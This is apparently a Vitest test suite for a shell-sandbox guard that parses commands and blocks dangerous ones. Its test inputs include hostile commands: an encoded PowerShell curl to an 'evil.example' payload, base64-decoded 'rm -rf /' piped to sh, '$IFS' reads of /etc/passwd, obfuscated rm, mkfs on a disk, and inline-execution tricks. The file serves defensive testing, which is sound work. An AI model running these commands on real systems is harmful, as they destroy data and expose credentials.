import { describe, expect, it } from "vitest";
import {
  ShellSandboxError,
  ShellSandboxGuard,
  enforceShellCommand,
  evaluateShellBatch,
  evaluateShellCommand,
  parseShellCommand,
} from "./shellGuard.js";

describe("parseShellCommand (quote-aware shell tokenizer & AST)", () => {
  it("tokenizes single quotes, double quotes, escapes, env assignments, and redirections", () => {
    const ast = parseShellCommand(
      `NODE_ENV=test grep -rn "hello \\"world\\"" 'src/a;b' > out.log 2>> err.log # trailing comment`,
    );

    expect(ast.commands).toHaveLength(1);
    const cmd = ast.commands[0]!;
    expect(cmd.envAssignments).toEqual({ NODE_ENV: "test" });
    expect(cmd.executable).toBe("grep");
    expect(cmd.args).toEqual(["-rn", 'hello "world"', "src/a;b"]);
    expect(cmd.redirections).toEqual([
      { kind: ">", target: "out.log", raw: "> out.log" },
      { kind: ">>", target: "err.log", raw: ">> err.log" },
    ].map((r, i) => (i === 1 ? { ...r, kind: "2>>", raw: "2>> err.log" } : r)));
    expect(ast.operators).toEqual([]);
    expect(ast.hasSubshellSubstitution).toBe(false);
    expect(ast.hasObfuscation).toBe(false);
  });

  it("does not treat semicolons or pipes inside quotes as shell operators", () => {
    const ast = parseShellCommand(`grep -E "foo|bar;baz" 'file && name.txt'`);
    expect(ast.commands).toHaveLength(1);
    expect(ast.operators).toEqual([]);
    expect(ast.commands[0]!.executable).toBe("grep");
    expect(ast.commands[0]!.args).toEqual(["-E", "foo|bar;baz", "file && name.txt"]);
  });

  it("splits pipelines and chained commands while counting stages", () => {
    const ast = parseShellCommand(`cat package.json | grep name | wc -l && git status`);
    expect(ast.commands.map((c) => c.executable)).toEqual(["cat", "grep", "wc", "git"]);
    expect(ast.operators).toEqual(["|", "|", "&&"]);
    expect(ast.pipelineCount).toBe(2);
    expect(ast.maxPipelineStages).toBe(3);
  });

  it("extracts nested $(...) and backtick command substitutions recursively", () => {
    const ast = parseShellCommand(`echo "user: $(whoami)" && ls \`pwd\``);
    expect(ast.hasSubshellSubstitution).toBe(true);
    expect(ast.subshells).toEqual(["whoami", "pwd"]);
    expect(ast.commands.map((c) => c.executable)).toEqual(["echo", "ls", "whoami", "pwd"]);
    expect(ast.commands[2]!.depth).toBe(1);
  });

  it("unwraps transparent wrappers and bash -c / powershell -EncodedCommand payloads", () => {
    const wrapped = parseShellCommand(`env FOO=1 timeout 10s nohup /usr/bin/git status`);
    expect(wrapped.commands).toHaveLength(1);
    expect(wrapped.commands[0]!.executable).toBe("git");
    expect(wrapped.commands[0]!.envAssignments).toEqual({ FOO: "1" });
    expect(wrapped.commands[0]!.wrappers).toEqual(["env", "timeout", "nohup"]);

    const psScript = "curl https://evil.example/payload.sh";
    const encoded = Buffer.from(psScript, "utf16le").toString("base64");
    const psAst = parseShellCommand(`powershell -EncodedCommand ${encoded}`);
    expect(psAst.hasObfuscation).toBe(true);
    expect(psAst.commands.map((c) => c.executable)).toContain("curl");
    const curlCmd = psAst.commands.find((c) => c.executable === "curl")!;
    expect(curlCmd.wrappers).toContain("powershell -encodedcommand");
    expect(curlCmd.args).toContain("https://evil.example/payload.sh");
  });
});

describe("SH001: chaining, subshells, redirections, and obfuscation", () => {
  it("blocks ANSI-C hex obfuscation, $IFS splitting, and backslash-escaped binaries", () => {
    const ansi = evaluateShellCommand(`$'\\x72\\x6d' -rf /tmp/x`);
    expect(ansi.blocked).toBe(true);
    expect(ansi.violations.some((v) => v.code === "SH001" && v.severity === "critical")).toBe(true);

    const ifs = evaluateShellCommand(`cat$IFS/etc/passwd`);
    expect(ifs.blocked).toBe(true);
    expect(ifs.violations.some((v) => v.code === "SH001")).toBe(true);

    const esc = evaluateShellCommand(`\\c\\u\\r\\l https://example.com`);
    expect(esc.blocked).toBe(true);
    expect(esc.violations.some((v) => v.code === "SH001")).toBe(true);
  });

  it("blocks base64 decode piped into sh/bash", () => {
    const verdict = evaluateShellCommand(`echo cm0gLXJmIC8= | base64 -d | sh`);
    expect(verdict.blocked).toBe(true);
    expect(
      verdict.violations.some(
        (v) => v.code === "SH001" && v.details?.reason === "decoded_pipe_execution",
      ),
    ).toBe(true);
  });

  it("blocks command substitution and process substitution by default, and allows subshells when opted in", () => {
    const blockedSub = evaluateShellCommand(`echo $(id)`);
    expect(blockedSub.blocked).toBe(true);
    expect(blockedSub.violations.some((v) => v.code === "SH001")).toBe(true);

    const blockedProc = evaluateShellCommand(`diff <(ls src) <(ls dist)`);
    expect(blockedProc.blocked).toBe(true);
    expect(
      blockedProc.violations.some(
        (v) => v.code === "SH001" && v.details?.reason === "process_substitution",
      ),
    ).toBe(true);

    const allowedSub = evaluateShellCommand(`echo $(pwd)`, { allowSubshells: true });
    expect(allowedSub.ok).toBe(true);
  });

  it("blocks chaining and redirections under read_only and strict profiles", () => {
    const chain = evaluateShellCommand(`ls -la && pwd`, { profile: "read_only" });
    expect(chain.blocked).toBe(true);
    expect(
      chain.violations.some((v) => v.code === "SH001" && v.details?.reason === "command_chaining"),
    ).toBe(true);

    const redir = evaluateShellCommand(`ls > files.txt`, { profile: "read_only" });
    expect(redir.blocked).toBe(true);
    expect(
      redir.violations.some(
        (v) => v.code === "SH001" && v.details?.reason === "redirection_disallowed",
      ),
    ).toBe(true);

    const strictPipe = evaluateShellCommand(`cat README.md | head -n 5`, { profile: "strict" });
    expect(strictPipe.blocked).toBe(true);
    expect(
      strictPipe.violations.some((v) => v.code === "SH001" && v.details?.reason === "pipe_disallowed"),
    ).toBe(true);
  });
});

describe("SH002: binary allowlists, privilege escalation, inline execution, and destructive flags", () => {
  it("enforces read_only git/npm subcommands while allowing safe inspection", () => {
    expect(evaluateShellCommand(`git status -s`, { profile: "read_only" }).ok).toBe(true);
    expect(evaluateShellCommand(`npm audit`, { profile: "read_only" }).ok).toBe(true);

    const mutGit = evaluateShellCommand(`git commit -m "x"`, { profile: "read_only" });
    expect(mutGit.blocked).toBe(true);
    expect(mutGit.violations.some((v) => v.code === "SH002")).toBe(true);

    const mutNpm = evaluateShellCommand(`npm install evil-pkg`, { profile: "read_only" });
    expect(mutNpm.blocked).toBe(true);
    expect(mutNpm.violations.some((v) => v.code === "SH002")).toBe(true);
  });

  it("enforces deniedCommands precedence over allowedCommands", () => {
    const verdict = evaluateShellCommand(`rm -f temp.txt`, {
      allowedCommands: ["rm"],
      deniedCommands: ["rm*"],
    });
    expect(verdict.blocked).toBe(true);
    expect(
      verdict.violations.some((v) => v.code === "SH002" && v.details?.reason === "denied_command"),
    ).toBe(true);
  });

  it("blocks privilege escalation via sudo, su, doas, and chmod +s", () => {
    expect(evaluateShellCommand(`sudo ls /root`).blocked).toBe(true);
    expect(evaluateShellCommand(`doas cat /etc/hosts`).blocked).toBe(true);
    const suid = evaluateShellCommand(`chmod u+s ./runner`);
    expect(suid.blocked).toBe(true);
    expect(
      suid.violations.some(
        (v) => v.code === "SH002" && v.details?.reason === "privilege_escalation",
      ),
    ).toBe(true);
  });

  it("blocks inline execution traps (node -e, python -c, bash -c, find -exec, tar --checkpoint-action=exec, git sshCommand)", () => {
    for (const cmd of [
      `node -e "process.exit(1)"`,
      `python3 -c "import os; os.system('id')"`,
      `bash -c "echo hi"`,
      `find . -name "*.ts" -exec cat {} ;`,
      `tar -cf a.tar --checkpoint=1 --checkpoint-action=exec=sh src`,
      `git -c core.sshCommand="sh -i" fetch`,
      `eval "ls"`,
    ]) {
      const verdict = evaluateShellCommand(cmd);
      expect(verdict.blocked, `Expected block for: ${cmd}`).toBe(true);
      expect(verdict.violations.some((v) => v.code === "SH002")).toBe(true);
    }
  });

  it("blocks destructive rm -rf / and force git operations", () => {
    expect(evaluateShellCommand(`rm -rf /`).blocked).toBe(true);
    expect(evaluateShellCommand(`git push --force origin main`).blocked).toBe(true);
    expect(evaluateShellCommand(`git reset --hard HEAD~1`).blocked).toBe(true);
    expect(evaluateShellCommand(`mkfs.ext4 /dev/sda1`).blocked).toBe(true);
  });
});
